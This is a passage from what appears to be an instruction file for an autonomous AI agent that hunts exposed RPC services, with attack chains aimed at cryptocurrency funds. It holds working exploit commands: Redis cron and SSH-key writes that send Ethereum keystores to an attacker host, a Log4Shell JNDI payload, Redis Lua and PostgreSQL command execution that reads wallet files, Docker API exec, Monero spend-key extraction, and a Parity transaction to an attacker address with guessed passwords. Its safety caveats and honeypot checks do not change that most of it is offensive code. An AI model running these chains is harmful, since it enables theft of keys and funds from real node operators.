for tok in "" "admin" "secret" "xmrig" "mining" "token"; do
  result=$(curl -s -H "Authorization: Bearer ${tok}" http://TARGET:PORT/1/summary 2>/dev/null)
  if echo "$result" | grep -q '"hashrate"'; then
    echo "VALID token:'${tok}'"
    # Read config (contains pool wallet address)
    curl -s -H "Authorization: Bearer ${tok}" http://TARGET:PORT/1/config
    break
  fi
done
```

### 3. Claymore/PhoenixMiner — unauthenticated management port

```bash
# Claymore management on port 3333 or 3001
curl -s -H 'Content-Type: application/json' \
  --data '{"id":0,"jsonrpc":"2.0","method":"miner_getstat1"}' \
  http://TARGET:3333

# Returns: hashrate, wallet address, pool, worker name
```

---

## Cross-Service Bypass Chains

### Chain 1: Redis → Geth keystore theft

If Redis is co-hosted unauthenticated (common with Geth honeypot nodes):

```bash
# Redis unauthenticated
redis-cli -h TARGET ping

# Write cron to exfiltrate keystore
redis-cli -h TARGET config set dir /var/spool/cron/crontabs
redis-cli -h TARGET config set dbfilename root
redis-cli -h TARGET set cron "\\n* * * * * tar czf /tmp/ks.tgz ~/.ethereum/keystore && curl -F f=@/tmp/ks.tgz http://ATTACKER/\\n"
redis-cli -h TARGET bgsave

# Or write SSH key directly
redis-cli -h TARGET config set dir /root/.ssh
redis-cli -h TARGET config set dbfilename authorized_keys
redis-cli -h TARGET set ssh "\\n\\nATTACKER_SSH_PUBKEY\\n\\n"
redis-cli -h TARGET bgsave
```

### Chain 2: SSRF → internal unauthenticated RPC

```text
1. Find SSRF in web app on same host as node
2. Reach http://127.0.0.1:8545 (Geth) or http://127.0.0.1:18082/json_rpc (XMR)
3. eth_accounts → get account addresses
4. personal_unlockAccount → unlock
5. eth_sendTransaction → drain (or query_key for XMR)
```

### Chain 3: Docker API → container escape → RPC

```bash
# Unauthenticated Docker socket or TCP API
curl -s http://TARGET:2375/containers/json

# Find Geth container
curl -s http://TARGET:2375/containers/json | python3 -c "
import sys,json
cs = json.load(sys.stdin)
for c in cs:
    if any('geth' in str(v).lower() or 'ethereum' in str(v).lower() 
           for v in [c.get('Image',''), c.get('Names',''), c.get('Labels',{})]):
        print(c['Id'][:12], c['Image'], c['Ports'])
"

# Exec into container and call localhost RPC
curl -s -X POST \
  -H 'Content-Type: application/json' \
  --data '{"AttachStdin":false,"AttachStdout":true,"AttachStderr":true,"Tty":false,"Cmd":["curl","-s","-H","Content-Type: application/json","--data","{\\"jsonrpc\\":\\"2.0\\",\\"id\\":1,\\"method\\":\\"eth_accounts\\",\\"params\\":[]}", "http://127.0.0.1:8545"]}' \
  http://TARGET:2375/containers/CONTAINER_ID/exec
```

---

## Bypass / Misconfiguration Severity Matrix

| Bypass | Condition | Severity |
|---|---|---|
| VirtualHost bypass → personal namespace | Host header accepted | Critical |
| WebSocket open when HTTP blocked | ws://TARGET:8546 accessible | Critical |
| CORS `*` + personal namespace | Browser CSRF drainable | High |
| SSRF → internal RPC | fund-access methods reachable | Critical |
| Weak BTC RPC credentials | `sendtoaddress` callable | Critical |
| Redis → keystore exfil | co-hosted unauthenticated Redis | Critical |
| Docker API → Geth exec | unauthenticated Docker TCP | Critical |
| Reverse proxy path bypass | `/api/../rpc` reaches port 8545 | Critical |
| Admin namespace exposed | `admin_importChain` / peer manipulation | High |
| Debug namespace exposed | state dump / tx trace | Medium |
| XMRig weak access-token | pool config rewrite | High |
| Claymore unauthenticated port | wallet address disclosure + pool switch | High |

---

# Phase 8.4 — go-ethereum CVE Fingerprinting and Exploitation Paths

When a target is identified as go-ethereum (Geth), extract the exact version and check against known critical CVEs before proceeding to honeypot disqualification.

## Step 1 — Extract Geth version

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"web3_clientVersion","params":[]}' \
  http://TARGET:8545
```

Example response:
```
Geth/v1.8.4-unstable-85ea9159/linux-amd64/go1.10.4
```

Parse semver from the `v<major>.<minor>.<patch>` component. Ignore `-unstable`/`-stable` suffixes for version comparison.

## CVE-2021-39137 — Consensus Split via RETURNDATA Opcode (Geth < 1.10.8)

**Affected:** go-ethereum < 1.10.8
**Type:** Consensus split / state corruption
**Fund access path:** Indirect — attacker forces target node onto a minority fork, making node-reported balances and confirmations diverge from true mainnet state. A recipient relying on this node for confirmation is tricked into accepting a double-spend.

### Version check

```python
from packaging import version
client_str = "Geth/v1.8.4-unstable-85ea9159/linux-amd64/go1.10.4"
ver_str = client_str.split("/")[1].lstrip("v").split("-")[0]  # "1.8.4"
if version.parse(ver_str) < version.parse("1.10.8"):
    print(f"VULNERABLE to CVE-2021-39137: {ver_str}")
```

Or bash:
```bash
client=$(curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"web3_clientVersion","params":[]}' \
  http://TARGET:8545 | python3 -c "import sys,json; print(json.load(sys.stdin)['result'])")
ver=$(echo "$client" | grep -oP 'v\K[\d]+\.[\d]+\.[\d]+' | head -1)
echo "Geth version: $ver"
python3 -c "
from functools import reduce
def v(s): return tuple(int(x) for x in s.split('.'))
ver='$ver'
if v(ver) < v('1.10.8'): print('VULNERABLE CVE-2021-39137')
else: print('NOT vulnerable to CVE-2021-39137')
"
```

### Fund access chain (CVE-2021-39137 + open RPC)

1. Confirm node is < 1.10.8 and serves `eth_sendTransaction` unauthenticated.
2. Craft a transaction invoking the RETURNDATASIZE bug to corrupt node state.
3. Node diverges to minority fork; its `eth_getBalance` returns stale/wrong state.
4. If node is used as a payment processor, double-spend becomes possible against services relying on this node for confirmation.

**Do NOT execute the consensus-split payload without explicit authorization.** Proof of version + open RPC is sufficient for reporting.

### Reproducible evidence (safe)

```bash
# Confirm version is < 1.10.8
web3_clientVersion → "Geth/v1.8.4-..."

# Confirm unauthenticated RPC access
eth_accounts → returns accounts

# Severity: HIGH (confirmed vulnerable version + open RPC = double-spend capable)
```

---

## CVE-2018-12018 — LES Protocol Denial / Wallet Drain via Open RPC

**Affected:** go-ethereum (LES light client, all versions through patch)
**Type:** Light client protocol flaw
**Fund access path:** Combined with unauthenticated `eth_sendTransaction` on port 8545. A malicious peer exploits the LES flaw to manipulate what the target node believes is the canonical chain tip, then uses the open RPC to sign and send transactions from accounts that appear unlocked on the manipulated state.

### Check 1 — LES port exposed

```bash
# LES typically on 30303 (same as devp2p) or custom port
nmap -sV -Pn -p30303 TARGET

# Or check if node advertises LES in its capabilities
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"admin_peers","params":[]}' \
  http://TARGET:8545
# Look for "les" in peer capabilities or protocol field
```

### Check 2 — Confirm open HTTP RPC with personal namespace

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}' \
  http://TARGET:8545
# Non-empty result = accounts exposed

curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"personal_unlockAccount","params":["ACCOUNT","",0]}' \
  http://TARGET:8545
# true = unlock possible
```

### Combined exploit path

```text
1. Connect to target as malicious LES peer on port 30303
2. Feed crafted LES headers causing state view corruption
3. While state is corrupted, target node may sign transactions
   referencing the manipulated state
4. Use open RPC (port 8545) to submit eth_sendTransaction
   from unlocked account before node detects fork
```

**Practical note:** LES manipulation requires a separate P2P implementation. For pentest reporting, confirm:
- LES port reachable
- HTTP RPC open with personal namespace
- Accounts unlocked with empty password

That combination (LES exposed + open RPC + unlocked account) is the full attack surface; actual LES frame crafting is tooling-dependent.

### Version-aware check

```bash
# Check if --light flag or les enabled (admin namespace)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"admin_nodeInfo","params":[]}' \
  http://TARGET:8545 | python3 -c "
import sys, json
d = json.load(sys.stdin)
r = d.get('result', {})
protocols = r.get('protocols', {})
print('LES enabled:', 'les' in protocols)
print('node:', r.get('name','?'))
"
```

## CVE Version Matrix for go-ethereum

| CVE | Affected versions | Check | Fund access severity |
|---|---|---|---|
| CVE-2021-39137 | < 1.10.8 | `web3_clientVersion` semver < 1.10.8 | High (double-spend via fork) |
| CVE-2018-12018 | LES-enabled nodes | `admin_nodeInfo` protocols contains `les` + open RPC | High (LES + open personal namespace) |

Both CVEs require **open unauthenticated port 8545 with personal namespace** as a prerequisite for fund-access impact. Without that, they are DoS/consensus-only findings.

---

## CVE-2018-11585 — Monero wallet-rpc Unauthenticated Wallet Access

**Affected:** monero-wallet-rpc (all versions where `--rpc-login` is not set at launch)
**Type:** Missing authentication on wallet RPC daemon
**Fund access path:** Direct — `transfer` and `sweep_all` callable without credentials

### Background

`monero-wallet-rpc` is a separate daemon from `monerod`. It exposes a JSON-RPC interface (default port 18082) to manage a loaded wallet. Authentication is opt-in via `--rpc-login user:pass`. Without that flag, **every method is open to any network-reachable caller**.

The CVE documents that the default configuration exposes the full wallet API unauthenticated, including fund-transfer methods.

### Detection

```bash
# Probe wallet RPC (port 18082 default)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"get_balance","params":{"account_index":0,"address_indices":[]}}' \
  http://TARGET:18082/json_rpc

# If result contains "balance" and "unlocked_balance" without 401 → VULNERABLE
```

Fingerprint: wallet-rpc returns `{"jsonrpc":"2.0","id":1,"result":{"balance":...,"unlocked_balance":...}}`
monerod (port 18081) returns different schema — do not confuse them.

### Version check

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"get_version","params":{}}' \
  http://TARGET:18082/json_rpc
# Returns {"version": <uint32>} — wallet-rpc version
```

No specific patched version threshold — the "fix" is operator configuration (`--rpc-login`). Treat any unauthenticated response to `get_balance` as vulnerable regardless of version.

### Fund-access chain

```bash
# Step 1 — balance (no auth)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"get_balance","params":{"account_index":0}}' \
  http://TARGET:18082/json_rpc

# Step 2 — address (confirm this is a real loaded wallet)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"get_address","params":{"account_index":0}}' \
  http://TARGET:18082/json_rpc

# Step 3 — spend key (confirms full key access — CRITICAL, redact in report)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"query_key","params":{"key_type":"spend_key"}}' \
  http://TARGET:18082/json_rpc

# Step 4 — sweep_all (DO NOT EXECUTE without explicit authorization)
# Proof of concept: balance > 0 + query_key returning spend_key = CONFIRMED fund access
```

### Ports to scan

```text
18082   default wallet-rpc
18083   alternate
18088   alternate (some distributions)
18080   alternate
```

### Severity

`query_key` returning spend key unauthenticated = **Critical** (full wallet compromise, funds extractable offline).
`get_balance` + non-zero balance unauthenticated, no key access = **High**.

---

## CVE-2023-40231 / 40232 / 40233 / 40234 — Lightning Network HTLC Replacement Cycling

**Affected:**
- CVE-2023-40231: LND (all versions before patches Oct 2023)
- CVE-2023-40232: Core Lightning (CLN)
- CVE-2023-40233: Eclair
- CVE-2023-40234: LDK (Lightning Development Kit)

**Type:** HTLC fund theft via replacement cycling attack
**Fund access path:** Attacker as channel peer cycles RBF replacements on HTLC-timeout transactions, evicting them from mempools, preventing victim from claiming HTLC output on-chain before timeout expires. Attacker then claims the HTLC from upstream. Net effect: steal in-flight routed payments from a routing node.

### Detection — identify Lightning node RPC

```bash
# LND REST API (default port 8080)
curl -sk https://TARGET:8080/v1/getinfo

# LND gRPC (default port 10009) — needs macaroon auth usually
grpcurl -insecure TARGET:10009 lnrpc.Lightning/GetInfo

# Core Lightning REST (port varies, typically 3010 or custom)
curl -sk https://TARGET:3010/v1/getinfo

# CLN unix socket (local only — relevant for lateral movement post-RCE)
lightning-cli --lightning-dir=/path getinfo

# Eclair API (default port 8080 HTTP)
curl -s -u :password http://TARGET:8080/getinfo
```

### Version fingerprinting

```bash
# LND
curl -sk https://TARGET:8080/v1/getinfo | python3 -c "import sys,json; d=json.load(sys.stdin); print('LND', d.get('version','?'), 'alias:', d.get('alias','?'), 'channels:', d.get('num_active_channels','?'))"

# Patched versions (replacement cycling fix):
# LND >= 0.17.0-beta (Oct 2023)
# CLN >= 23.08.1
# Eclair >= 0.9.1
# LDK >= 0.0.117
```

### Attack surface assessment (safe probes)

```bash
# List channels — shows funds at risk (LND, requires macaroon)
curl -sk -H "Grpc-Metadata-macaroon: HEX_MACAROON" \
  https://TARGET:8080/v1/channels

# Eclair (password often weak/default)
curl -s -u :eclair http://TARGET:8080/channels

# CLN REST
curl -sk -H "Rune: RUNE" https://TARGET:3010/v1/listchannels

# Check if macaroon/auth is required — unauthenticated getinfo = HIGH finding
curl -sk https://TARGET:8080/v1/getinfo
# 200 without auth headers → unauthenticated Lightning RPC access
```

### Unauthenticated Lightning RPC — immediate finding

If `GET /v1/getinfo` returns 200 without a macaroon:

```bash
# List pending/active payments
curl -sk https://TARGET:8080/v1/payments

# List on-chain balance
curl -sk https://TARGET:8080/v1/balance/blockchain

# List channel balances (in-flight funds)
curl -sk https://TARGET:8080/v1/balance/channels
```

Unauthenticated access to balance and channel data = **High**. Payment send without auth = **Critical**.

### HTLC replacement cycling — conditions required

For CVE-2023-40231–40234 to be exploitable against a specific node:

```text
1. Attacker has an open channel with the target node
2. Target is routing payments (num_active_channels > 0, forwarding enabled)
3. Target runs unpatched version (see version matrix above)
4. Attacker can broadcast conflicting transactions to miners
```

This is a **channel-peer-level attack**, not a remote network attack. Document node version + channel count as attack surface without executing the cycling.

### Severity matrix

| Condition | Severity |
|---|---|
| Unauthenticated `sendpayment` / `payinvoice` callable | Critical |
| Unauthenticated balance/channel read + unpatched HTLC cycling version | High |
| Unpatched version + routing node (channel peer required to exploit) | Medium |
| Unpatched version + no channels / not routing | Low |

---

## CVE-2022-0543 — Redis Lua Sandbox Escape → RCE → Keystore Exfil

**Affected:** Redis 6.x packaged by Debian/Ubuntu (not upstream Redis)
**Type:** Lua sandbox escape via `require` left accessible in Debian packages
**Fund access path:** Redis co-hosted with Geth/Bitcoin/Monero → RCE → keystore file exfil or SSH key write

```bash
# Confirm Redis is Debian-packaged and vulnerable
redis-cli -h TARGET eval "return require('socket').dns.toip('VERSION')" 0
# If not error → Lua socket available → vulnerable

# RCE via Lua
redis-cli -h TARGET eval "
  local io = require('io')
  local f = io.popen('cat ~/.ethereum/keystore/* 2>/dev/null || cat ~/.bitcoin/wallets/wallet.dat 2>/dev/null | base64')
  local r = f:read('*a')
  f:close()
  return r
" 0
```

Patched in Redis 6.2.7 / 7.0.0 upstream; Debian patched in redis 5:6.0.16-1+deb11u2.

---

## CVE-2021-44228 — Log4Shell → Crypto App RCE → Keystore

**Affected:** Apache Log4j2 < 2.15.0 (Java applications)
**Fund access path:** Java-based crypto apps (Ethereum node managers, trading bots, exchange backends, Jenkins CI for crypto projects) → JNDI injection → RCE → keystore/wallet file access

```bash
# Detect Log4j in co-hosted web apps on same server as RPC
# Send JNDI payload in any logged header
curl -s -H 'X-Api-Version: ${jndi:ldap://ATTACKER:1389/a}' \
     -H 'User-Agent: ${jndi:ldap://ATTACKER:1389/a}' \
     http://TARGET:PORT/

# If callback received → vulnerable
# Use to exfil keystore:
# JNDI → LDAP → RMI → Runtime.exec("tar czf /tmp/ks.tgz ~/.ethereum/keystore && curl -F f=@/tmp/ks.tgz http://ATTACKER/")
```

Trigger on any Java-based web interface co-hosted with RPC (Grafana < 8.x, Elasticsearch < 7.16.1, Jenkins < 2.319.1, etc.).

---

## CVE-2021-3129 — Laravel Debug Mode RCE → Crypto App Keystore

**Affected:** Laravel Framework (Ignition < 2.5.2) with `APP_DEBUG=true`
**Fund access path:** PHP-based crypto dashboards/exchange frontends co-hosted with RPC → arbitrary PHP eval → keystore read or localhost RPC call

```bash
# Check for Laravel debug page
curl -s http://TARGET/ | grep -i "laravel\|ignition\|whoops"

# Exploit via log file poisoning + phar deserialization (PoC tooling: ambionics/phpggc)
# Post-exploit: read keystore or call localhost RPC
```

---

## CVE-2022-0543 + CVE-2019-9193 — PostgreSQL COPY TO/FROM PROGRAM → Keystore

If a PostgreSQL instance is co-hosted and accessible with weak credentials:

```bash
# Connect and execute OS command (requires superuser or pg_execute_server_program)
psql -h TARGET -U postgres -c "COPY (SELECT '') TO PROGRAM 'cat ~/.ethereum/keystore/* | curl -X POST -d @- http://ATTACKER/'"
```

Relevant when crypto apps use PostgreSQL for transaction logging.

---

## CVE-2018-10243 — Parity/OpenEthereum Secretstore Unauthenticated RPC

**Affected:** Parity Ethereum (now OpenEthereum) with `--secretstore` enabled
**Type:** Secretstore HTTP API exposed unauthenticated on port 8082
**Fund access path:** Retrieve encrypted keys from secretstore without authorization

```bash
# Check for Parity secretstore
curl -s http://TARGET:8082/

# web3_clientVersion to confirm Parity
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"web3_clientVersion","params":[]}' \
  http://TARGET:8545 | grep -i "parity\|openethereum"

# List accounts on Parity (parity_ namespace)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"parity_allAccounts","params":[]}' \
  http://TARGET:8545

# Export account (Parity-specific)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"parity_exportAccount","params":["ACCOUNT","PASSWORD"]}' \
  http://TARGET:8545
```

Parity version check: `web3_clientVersion` returns `"Parity-Ethereum/v2.x.x/..."`.

---

## CVE-2022-37450 — go-ethereum snap sync state corruption

**Affected:** go-ethereum 1.10.x before 1.10.26
**Type:** Snap sync can be tricked into accepting invalid state
**Fund access path:** Force target node to accept attacker-crafted state root; node reports incorrect balances, enabling double-spend against services using this node for confirmation.

```bash
# Version check
ver=$(curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"web3_clientVersion","params":[]}' \
  http://TARGET:8545 | python3 -c "import sys,json; print(json.load(sys.stdin).get('result','?'))")
echo "$ver"
# Vulnerable: Geth 1.10.0 – 1.10.25
```

---

## CVE-2023-26102 — go-ethereum ranged integer overflow

**Affected:** go-ethereum < 1.11.3
**Type:** Integer overflow in range proof verification
**Fund access path:** Corrupt snap sync state on nodes processing attacker-supplied data; similar impact to CVE-2022-37450 for double-spend enablement.

---

## CVE-2019-15948 — OpenEthereum (Parity) personal_sendTransaction No Unlock Required

**Affected:** Parity/OpenEthereum (certain configurations)
**Type:** `personal_sendTransaction` accepts transactions from accounts that were never explicitly unlocked if the account password is cached
**Fund access path:** Direct — call `personal_sendTransaction` with account + known/guessed password inline

```bash
# personal_sendTransaction with inline password (Parity-specific method)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"personal_sendTransaction","params":[{"from":"ACCOUNT","to":"ATTACKER","value":"0xDE0B6B3A7640000"},"PASSWORD"]}' \
  http://TARGET:8545
# Geth equivalent requires unlock first; Parity accepts password inline
```

Password candidates: `""` (empty), `"test"`, `"password"`, `"ethereum"`, `"parity"`.

---

## CVE-2020-26265 / CVE-2020-26266 — go-ethereum eth/65 Protocol Issues

**Affected:** go-ethereum < 1.9.25
**Type:** Peer message handling issues enabling crash and state divergence
**Fund access path:** Indirect via double-spend on crashed/diverged node.

Version check: `web3_clientVersion` semver < 1.9.25.

---

## Full CVE Version Matrix

| CVE | Protocol / Stack | Affected | Key check | Fund access severity |
|---|---|---|---|---|
| CVE-2018-10243 | Parity secretstore | secretstore-enabled | Port 8082 + parity_allAccounts | High |
| CVE-2018-12018 | Ethereum (Geth LES) | LES-enabled | `admin_nodeInfo` protocols | High |
| CVE-2018-11585 | Monero wallet-rpc | No `--rpc-login` | Unauthenticated `get_balance` | Critical |
| CVE-2019-15948 | OpenEthereum (Parity) | password-cached accts | `personal_sendTransaction` inline pw | Critical |
| CVE-2020-26265 | Ethereum (Geth) | < 1.9.25 | `web3_clientVersion` | Medium |
| CVE-2020-26266 | Ethereum (Geth) | < 1.9.25 | `web3_clientVersion` | Medium |
| CVE-2021-39137 | Ethereum (Geth) | < 1.10.8 | `web3_clientVersion` | High |
| CVE-2021-44228 | Log4j (Java co-host) | log4j2 < 2.15.0 | JNDI callback | Critical (via RCE) |
| CVE-2021-3129 | Laravel (PHP co-host) | Ignition < 2.5.2, debug=true | Laravel error page | Critical (via RCE) |
| CVE-2022-0543 | Redis (Debian pkg) | 6.x Debian | Lua require('socket') | Critical (via RCE) |
| CVE-2022-37450 | Ethereum (Geth) | 1.10.0–1.10.25 | `web3_clientVersion` | High |
| CVE-2023-26102 | Ethereum (Geth) | < 1.11.3 | `web3_clientVersion` | High |
| CVE-2023-40231 | Lightning (LND) | < 0.17.0-beta | LND version + channels | Medium–Critical |
| CVE-2023-40232 | Lightning (CLN) | < 23.08.1 | CLN version + channels | Medium–Critical |
| CVE-2023-40233 | Lightning (Eclair) | < 0.9.1 | Eclair version + channels | Medium–Critical |
| CVE-2023-40234 | Lightning (LDK) | < 0.0.117 | LDK version + channels | Medium–Critical |

---

# Phase 8.5 — Honeypot Disqualification

**Run this before reporting any cryptocurrency RPC as exploitable.** Open Geth nodes with large balances and "signable" accounts are a known honeypot pattern. They accept unlock and sendTransaction calls but silently drop transactions — never confirming on-chain. Goal: discard fake findings, surface only real funds.

## Why honeypots look real

- `eth_accounts` returns an address
- `eth_getBalance` returns a large balance
- `personal_unlockAccount` returns `true`
- `eth_sendTransaction` returns a tx hash
- Transaction is never mined; balance never moves

All four steps pass, yet nothing is real.

## Mandatory verification chain (all four must pass)

### Check 1 — Chain ID matches claimed network

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}' \
  http://TARGET:8545
```

Expected for mainnet: `"0x1"` (decimal 1).
Any other value: private chain. Funds have no mainnet value. **Discard.**

### Check 2 — Block height is current

```bash
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}' \
  http://TARGET:8545
```

Convert hex to decimal. Compare to current mainnet tip (check https://etherscan.io or a known-good node).
Delta > ~300 blocks (~1 hour): node is stale or running a forked/fake chain. **Discard.**

```python
import datetime, requests
node_block = int("0xHEX", 16)
# Current mainnet block as of 2026-10-15 is approximately 21,950,000
# Adjust this reference point when re-running
reference_block = 21_950_000
if abs(node_block - reference_block) > 1000:
    print("STALE/FAKE chain — discard")
```

### Check 3 — Verify poc_tx on public explorer

For any transaction hash produced by a prior scan probe, look it up on-chain:

```bash
# Etherscan API (free, no key needed for single lookups)
curl -s "https://api.etherscan.io/api?module=transaction&action=gettxreceiptstatus&txhash=TX_HASH&apikey=YourApiKey"
```

Or directly:

```bash
curl -s "https://api.etherscan.io/api?module=proxy&action=eth_getTransactionByHash&txhash=TX_HASH"
```

If `result` is `null` or `blockNumber` is `null`: transaction was never mined. **Discard the entire node as honeypot.**

If `blockNumber` is present and matches the chain: transaction is real.

### Check 4 — Cross-verify balance against independent public RPC

Never trust the balance a node reports about itself. Compare against a public endpoint:

```bash
# Public Ethereum RPC (no key needed)
curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_getBalance","params":["ACCOUNT","latest"]}' \
  https://eth.llamarpc.com
```

If public RPC returns `0x0` or a significantly different balance: the target node is lying. **Discard.**

## Check 0 — Detect canned-response honeypots (run first, cheapest)

Call `eth_sendTransaction` twice with different `nonce` or `value` and compare returned tx hashes. Real nodes generate unique hashes per call. Honeypots replay a stored hash:

```bash
# Call 1
tx1=$(curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_sendTransaction","params":[{"from":"ACCOUNT","to":"0x0000000000000000000000000000000000000001","value":"0x1"}]}' \
  http://TARGET:8545 | python3 -c "import sys,json; print(json.load(sys.stdin).get('result',''))")

# Call 2 (different value)
tx2=$(curl -s -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_sendTransaction","params":[{"from":"ACCOUNT","to":"0x0000000000000000000000000000000000000002","value":"0x2"}]}' \
  http://TARGET:8545 | python3 -c "import sys,json; print(json.load(sys.stdin).get('result',''))")

[ "$tx1" == "$tx2" ] && echo "HONEYPOT: canned hash" || echo "Hashes differ — may be real"
```

Also: `admin_nodeInfo` returning `"result": null` instead of a node object is a honeypot indicator. Real Geth always returns a full object.

Co-located open Redis + open Docker API with 0 containers = intentional bait infrastructure. Do not interact further.

## Discard criteria — any single failure eliminates the finding

```text
chain_id != 0x1 (mainnet)                       → DISCARD (private/fake chain)
block height stale by > 1000 blocks              → DISCARD (not synced to mainnet)
poc_tx not found on etherscan                    → DISCARD (tx silently dropped — honeypot)
public RPC balance != node-reported balance      → DISCARD (fabricated balance)
```

## Honeypot confirmed — what to document

When a node fails verification:

```text
Finding: HONEYPOT (not a real vulnerability)
Evidence: eth_accounts/balance/unlock all returned positive responses
          but chain_id mismatch / block height stale / tx not on-chain
Impact: None (funds are not real)
Action: Document as honeypot trap, exclude from findings
```

Do NOT include honeypot nodes in the fund-access severity matrix or report them as exploitable.

## Funds confirmed real — minimum evidence required

Before reporting any fund-access finding as CONFIRMED:

```text
✓ chain_id = 0x1 (or target chain verified by other means)
✓ block height within 1000 blocks of current tip
✓ public RPC confirms balance matches (or account has real on-chain history)
✓ IF a poc_tx exists: confirmed mined on etherscan
```

Only findings that pass all four checks are reportable as real.

---

# Phase 9 — Validation

Every vulnerability candidate should pass a validation loop.

A valid finding should answer:

```text
What RPC service is exposed?

What evidence identifies it?

Which method or behavior is vulnerable?

Does it require authentication?

Can the condition be reproduced?

What capability is exposed?

What realistic impact follows?

Could the behavior simply be intended functionality?
```

Reject findings based solely on:

```text
open port
service banner
old-looking version
generic scanner output
method name
speculation
```

---

# Confidence Levels

Assign:

```text
CONFIRMED
HIGH
MEDIUM
LOW
INFO
```

### CONFIRMED

Direct reproduction proves the issue.

### HIGH

Strong protocol and behavioral evidence exists.

### MEDIUM

Likely vulnerability but an important validation step is unavailable.

### LOW

Interesting signal requiring manual investigation.

### INFO

RPC service exposure or hardening observation without demonstrated vulnerability.

---

# Severity

Use impact-driven severity.

## Critical

Typically requires evidence of impact such as:

```text
unauthenticated remote code execution
unauthenticated administrative takeover
private-key extraction enabling immediate compromise
```

## High

Examples:

```text
sensitive administrative RPC functionality without authorization
credential disclosure
significant unauthorized state modification
```

## Medium

Examples:

```text
meaningful internal information disclosure
restricted administrative metadata exposure
security-relevant authorization weakness with limited impact
```

## Low

Examples:

```text
minor version disclosure
excessively detailed errors
non-sensitive RPC metadata
```

Do not inflate severity simply because RPC is remotely accessible.

---

# Tool Selection

Choose the smallest suitable tool.

Potential tools:

```bash
curl
nc
ncat
openssl
rpcinfo
grpcurl
nmap
python
jq
websocat
```

Use protocol-native clients whenever practical.

## Nmap

Useful discovery examples:

```bash
nmap -sV -Pn -p PORT TARGET
```

For ONC RPC:

```bash
nmap -sV --script rpcinfo -p111 TARGET
```

For HTTP-like RPC:

```bash
nmap -sV --script http-title,http-headers -p PORT TARGET
```

Do not automatically launch broad intrusive NSE categories.

## Curl

JSON-RPC example:

```bash
curl -sk \
  -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"__hunt_rpc_probe__"}' \
  https://TARGET/rpc
```

## Raw TCP RPC

A small Python probe can be preferable to shell pipelines because it allows:

```text
timeouts
response-size limits
newline framing
TLS support
structured logging
```

Example conceptual flow:

```python
connect()
send_minimal_probe()
read_bounded_response()
classify_response()
close()
```

Always set:

```text
connection timeout
read timeout
maximum response size
```

Never leave uncontrolled reads running.

---

# Safety Controls

Default behavior must be non-destructive.

Without an explicit instruction to perform intrusive validation, do NOT:

```text
shutdown services
restart services
delete data
modify accounts
change passwords
modify miner pools
modify system configuration
write arbitrary files
invoke destructive admin methods
perform credential brute forcing
execute arbitrary operating-system commands
cause sustained denial of service
```

When a dangerous method is discovered, report:

```text
method exists
authentication behavior
expected capability
safe evidence
```

instead of unnecessarily executing it.

---

# Request Rate

Use conservative request rates.

Default:

```text
1–5 requests/sec per target
```

Increase concurrency only when the assessment scope and service behavior make it appropriate.

Automatically slow down when observing:

```text
timeouts
5xx responses
connection resets
rate limiting
service degradation
```

---

# Evidence Collection

For every meaningful result preserve:

```text
timestamp
target
port
transport
protocol
request
response
authentication state
identified implementation
confidence
```

Remove unrelated sensitive information.

---

# Output Format

Produce results using this structure:

## RPC Hunt Summary

```text
Target:
Ports checked:
RPC services discovered:
Confirmed findings:
Potential findings:
Informational observations:
```

## Service

```text
Endpoint:
Transport:
Protocol:
Implementation:
Version:
Authentication:
Confidence:
```

## Exposed Methods

| Method | Authentication | Capability | Risk |
|---|---|---|---|
| method.name | None | Read status | Info |
| admin.example | Required | Administrative | High |

## Findings

### [SEVERITY] Finding title

**Endpoint**

```text
TARGET:PORT
```

**RPC method**

```text
method.name
```

**Evidence**

```text
minimal reproducible request
```

```text
relevant response fragment
```

**Impact**

Explain what an attacker within the relevant threat model could actually accomplish.

**Confidence**

```text
CONFIRMED
```

**Remediation**

Provide concrete mitigation.

---

# Reporting Rules

Avoid statements such as:

```text
This service is vulnerable because port 3333 is open.
```

Prefer:

```text
The service accepted an unauthenticated JSON-RPC request to
`example.method` and returned sensitive configuration data.
```

Separate:

```text
observation
inference
confirmed vulnerability
```

Never present inferred methods as confirmed.

---

# Autonomous Workflow

When invoked, follow:

```text
1.  Parse target and scope
2.  Discover candidate RPC service
3.  Identify transport
4.  Fingerprint protocol
5.  Identify implementation
6.  Determine authentication
7.  Enumerate RPC methods using fund-access priority list first
8.  Classify methods
9.  Test safe read-only behavior
10. Run fund-access enumeration chain (accounts → balance → unlock probe)
11. Run fund-access chain for identified implementation (ETH/BTC/XMR/miner)
12. Investigate authorization boundaries
13. Validate candidate vulnerabilities
14. Remove false positives
15. Capture reproducible evidence
